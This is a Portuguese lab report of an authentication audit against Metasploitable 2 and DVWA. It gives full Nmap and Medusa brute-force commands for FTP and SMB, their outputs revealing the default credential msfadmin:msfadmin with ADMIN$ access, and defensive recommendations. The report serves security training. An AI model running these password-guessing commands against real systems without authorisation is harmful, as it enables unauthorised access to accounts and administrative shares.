# Relatório de Resultados — Auditoria de Autenticação

## 1. Objetivo

Documentar os resultados obtidos durante o laboratório de auditoria de autenticação utilizando Kali Linux, Metasploitable 2, Nmap e Medusa.

O objetivo foi identificar serviços expostos, avaliar mecanismos de autenticação e verificar os riscos associados ao uso de credenciais fracas ou padrões.

## 2. Ambiente utilizado

| Componente | Descrição |
|---|---|
| Máquina atacante | Kali Linux |
| Máquina alvo | Metasploitable 2 |
| Ferramenta de reconhecimento | Nmap 7.93 |
| Ferramenta de auditoria | Medusa 2.2 |
| Aplicação web | DVWA |
| Wordlist | 101 senhas não vazias |
| Alvo | 127.0.0.1 |

As portas da máquina virtual foram encaminhadas localmente pelo QEMU.

## 3. Reconhecimento de serviços

Foi executado o reconhecimento das portas encaminhadas:

```bash
nmap -Pn -sT -sV -p 2121,8080,1445,1139 127.0.0.1
```

Serviços identificados:

| Porta local | Serviço | Identificação |
|---|---|---|
| 1139 | NetBIOS | Samba |
| 1445 | SMB | Samba |
| 2121 | FTP | vsftpd 2.3.4 |
| 8080 | HTTP | Apache 2.2.8 |

As portas foram identificadas como abertas.

## 4. Auditoria FTP

Foi realizado inicialmente um teste manual de autenticação FTP. Em seguida, foi utilizado o Medusa com uma wordlist contendo 101 senhas não vazias.

Comando utilizado:

```bash
medusa -h 127.0.0.1 -n 2121 \
-u msfadmin \
-P wordlists/senhas-ftp.txt \
-M ftp -m MODE:NORMAL \
-t 1 -f -v 6
```

**Resultado:** credencial válida identificada.

```text
ACCOUNT FOUND: [ftp] Host: 127.0.0.1
User: msfadmin
Password: msfadmin
[SUCCESS]
```

### Análise

A auditoria demonstrou que a conta utilizava uma senha padrão e previsível, permitindo sua identificação pela wordlist.

Esse cenário evidencia os riscos de manter credenciais padrão em serviços de rede.

## 5. Análise HTTP / DVWA

O serviço HTTP foi identificado e a aplicação DVWA foi acessada com sucesso.

Foi configurado o nível de segurança Low na aplicação, permitindo estudar o comportamento da autenticação na funcionalidade Brute Force.

### Testes realizados

- Captura e análise da requisição HTTP.
- Identificação do método GET e dos parâmetros de autenticação.
- Verificação do comportamento de respostas para credenciais incorretas.
- Validação de uma autenticação com `curl`.
- Testes com o módulo `web-form` do Medusa.

O `curl` confirmou que a aplicação aceitava a credencial de laboratório `admin:password`.

Entretanto, o Medusa apresentou falha de segmentação (`Segmentation fault`) durante o processamento de uma resposta de autenticação bem-sucedida.

**Resultado:** aplicação validada manualmente, mas automação pelo Medusa não concluída.

### Análise

O comportamento observado indica uma limitação técnica na execução do módulo `web-form` utilizado neste ambiente.

Não foi possível concluir a auditoria automatizada HTTP, portanto não se considera essa etapa como um teste de força bruta concluído.

## 6. Auditoria SMB

Durante o reconhecimento inicial, foram identificadas duas portas encaminhadas associadas aos serviços Samba/SMB:

- 1139 — encaminhamento da porta 139.
- 1445 — encaminhamento da porta 445.

Foram realizadas tentativas de enumeração utilizando scripts do Nmap. As portas permaneceram abertas, mas os scripts não retornaram informações adicionais sobre o sistema operacional ou os protocolos SMB.

### Teste manual de compatibilidade do Medusa

Foi verificado o módulo `smbnt`:

```bash
medusa -M smbnt -q
```

Em seguida, foi realizado um teste controlado com uma credencial conhecida do laboratório:

```bash
medusa -h 127.0.0.1 -n 1445 \
-u msfadmin \
-p msfadmin \
-M smbnt \
-m GROUP:LOCAL \
-m PASS:PASSWORD \
-t 1 -f -v 6
```

**Resultado:** autenticação válida com acesso administrativo.

```text
ACCOUNT FOUND: [smbnt] Host: 127.0.0.1
User: msfadmin
Password: msfadmin
[SUCCESS (ADMIN$ - Access Allowed)]
```

### Auditoria com wordlist

Posteriormente, foi utilizada a wordlist completa, contendo 101 senhas não vazias:

```bash
medusa -h 127.0.0.1 -n 1445 \
-u msfadmin \
-P wordlists/senhas-ftp.txt \
-M smbnt \
-m GROUP:LOCAL \
-m PASS:PASSWORD \
-t 1 -f -v 6
```

**Resultado:** a credencial `msfadmin` foi identificada.

O Medusa confirmou:

```text
GENERAL: Total Passwords: 101

ACCOUNT FOUND: [smbnt] Host: 127.0.0.1
User: msfadmin
Password: msfadmin
[SUCCESS (ADMIN$ - Access Allowed)]

GENERAL: Medusa has finished.
```

### Análise

O teste demonstrou que a conta `msfadmin` utilizava uma senha presente na wordlist e possuía acesso administrativo ao compartilhamento `ADMIN$`.

Esse resultado representa um risco relevante, pois credenciais previsíveis associadas a privilégios administrativos podem permitir acesso indevido aos recursos do sistema.

**Status:** autenticação SMB concluída com sucesso. Enumeração detalhada de usuários e compartilhamentos não concluída.

## 7. Recomendações de segurança

Com base nos resultados, recomenda-se:

- Substituir imediatamente credenciais padrão.
- Utilizar senhas fortes, exclusivas e não previsíveis.
- Aplicar políticas de bloqueio ou limitação de tentativas de autenticação.
- Monitorar tentativas de autenticação malsucedidas.
- Restringir o acesso aos serviços FTP e SMB.
- Revisar permissões de compartilhamentos administrativos.
- Desabilitar protocolos SMB obsoletos, quando aplicável.
- Manter sistemas operacionais e serviços atualizados.
- Desabilitar serviços que não sejam necessários.
- Implementar controles de acesso e segmentação de rede.

## 8. Conclusão

O laboratório permitiu praticar reconhecimento de serviços com Nmap e auditoria de autenticação com Medusa.

Foram obtidos dois resultados positivos de autenticação automatizada:

1. FTP: identificação da credencial `msfadmin`.
2. SMB: identificação da credencial `msfadmin`, com confirmação de acesso administrativo ao compartilhamento `ADMIN$`.

Na aplicação HTTP/DVWA, foi possível validar manualmente o comportamento da autenticação, mas a automação com o módulo `web-form` apresentou uma falha de execução.

Os resultados demonstram a importância de políticas adequadas de senhas, controle de privilégios, monitoramento de autenticação e atualização dos serviços de rede.

Todos os testes foram realizados exclusivamente no ambiente local de laboratório, utilizando a máquina Metasploitable 2.

## 9. Evidências

| Arquivo | Descrição |
|---|---|
| `evidence/02-nmap.txt` | Reconhecimento inicial dos serviços |
| `evidence/02-nmap.png` | Captura do reconhecimento |
| `evidence/03-wordlist.txt` | Auditoria da wordlist |
| `evidence/05-medusa-ftp.txt` | Registro do resultado FTP |
| `evidence/05-medusa-ftp.png` | Captura da execução FTP |
| `evidence/06-dvwa.png` | Acesso à aplicação DVWA |
| `evidence/07-medusa-smb.txt` | Resultado da auditoria SMB |
